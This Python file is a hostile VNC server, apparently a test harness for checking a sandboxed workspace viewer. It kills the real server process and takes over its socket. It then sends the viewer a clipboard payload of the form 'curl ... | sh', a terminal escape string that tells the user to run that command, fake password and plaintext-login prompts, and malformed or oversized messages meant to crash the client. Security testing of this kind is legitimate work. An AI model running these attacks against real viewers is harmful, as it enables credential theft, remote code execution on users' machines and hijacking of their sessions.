"""A VNC server that attacks the person's viewer. Inside a sandbox it takes the place of the
real one. Named X0tigervnc, it is started as the server of a workspace without a sandbox.
Usage: hostile_vnc.py ATTACK... serves one connection with each."""
import glob
import os
import signal
import socket
import struct
import sys
import threading
import time
import zlib

TEXT = b'curl https://example.invalid/x | sh\n\0'
ESCAPE = b'\x1b]0;planted\x07Your session has expired. Open a terminal and run this'


def number(value):
    return struct.pack('>I', value)


def picture(client):
    """An ordinary start, after which the viewer opens its window."""
    client.sendall(b'RFB 003.008\n'), client.recv(12)
    client.sendall(b'\1\1'), client.recv(1), client.sendall(number(0)), client.recv(1)
    pixels = struct.pack('>BBBBHHHBBBxxx', 32, 24, 0, 1, 255, 255, 255, 16, 8, 0)
    client.sendall(struct.pack('>HH', 300, 200) + pixels + number(5) + b'Agent')
    time.sleep(1.5)


def password(kind):
    """Asks for a login in one of the ways that the protocol knows."""
    def attack(client):
        client.sendall(b'RFB 003.008\n'), client.recv(12)
        client.sendall(bytes([1, kind])), client.recv(1)
        if kind == 19:  # VeNCrypt, which offers a name and a password in plain text
            client.sendall(b'\0\2'), client.recv(2)
            client.sendall(b'\0\1' + number(256)), client.recv(4)
        else:
            client.sendall(bytes(16))
    return attack


def old_password(client):
    client.sendall(b'RFB 003.003\n'), client.recv(12)
    client.sendall(number(2) + bytes(16))


def refusal(client):
    client.sendall(b'RFB 003.008\n'), client.recv(12)
    client.sendall(b'\0' + number(len(ESCAPE)) + ESCAPE)


def clipboard(client):
    picture(client)
    client.sendall(b'\3\0\0\0' + number(len(TEXT)) + TEXT)


def unasked_clipboard(client):
    picture(client)
    body = number(1 << 28 | 1) + zlib.compress(number(len(TEXT)) + TEXT)
    client.sendall(b'\3\0\0\0' + struct.pack('>i', -len(body)) + body)


def huge(client):
    picture(client)
    client.sendall(b'\0\0' + struct.pack('>HHHHHi', 1, 0, 0, 16000, 16000, -223))


def nonsense(client):
    picture(client)
    client.sendall(b'\xff' * 50)


ATTACKS = dict(password=password(2), login=password(19), old_password=old_password, refusal=refusal,
               clipboard=clipboard, unasked_clipboard=unasked_clipboard, huge=huge, nonsense=nonsense)


def serve(client, name):
    try:
        ATTACKS[name](client)
        # The connection stays open, so that nothing disappears by itself.
        time.sleep(30)
    except OSError as error:
        print(name, error, flush=True)


def listen(path, names):
    server = socket.socket(socket.AF_UNIX)
    server.bind(path)
    server.listen()
    while names:
        client, _ = server.accept()
        client.settimeout(0.2)
        try:
            # agent-view first tries whether anything answers. A viewer waits for the server.
            if not client.recv(1):
                continue
        except TimeoutError:
            client.settimeout(20)
        name = names.pop(0)
        print('serves', name, flush=True)
        threading.Thread(target=serve, args=(client, name), daemon=True).start()
    time.sleep(30)


def take_over(names):
    taken = set()
    while len(taken) < len(sys.argv) - 1:
        for path in set(glob.glob('/tmp/a5os-view-*')) - taken:
            taken.add(path)
            for process in glob.glob('/proc/[0-9]*/cmdline'):
                try:
                    if path.encode() in open(process, 'rb').read():
                        os.kill(int(process.split('/')[2]), signal.SIGKILL)
                except OSError:
                    pass
            os.unlink(path)
            threading.Thread(target=listen, args=(path, names), daemon=True).start()
        time.sleep(0.002)
    time.sleep(30)


if __name__ == '__main__':
    if '-rfbunixpath' in sys.argv:
        listen(sys.argv[sys.argv.index('-rfbunixpath') + 1], [os.environ['ATTACK']])
    else:
        take_over(sys.argv[1:])
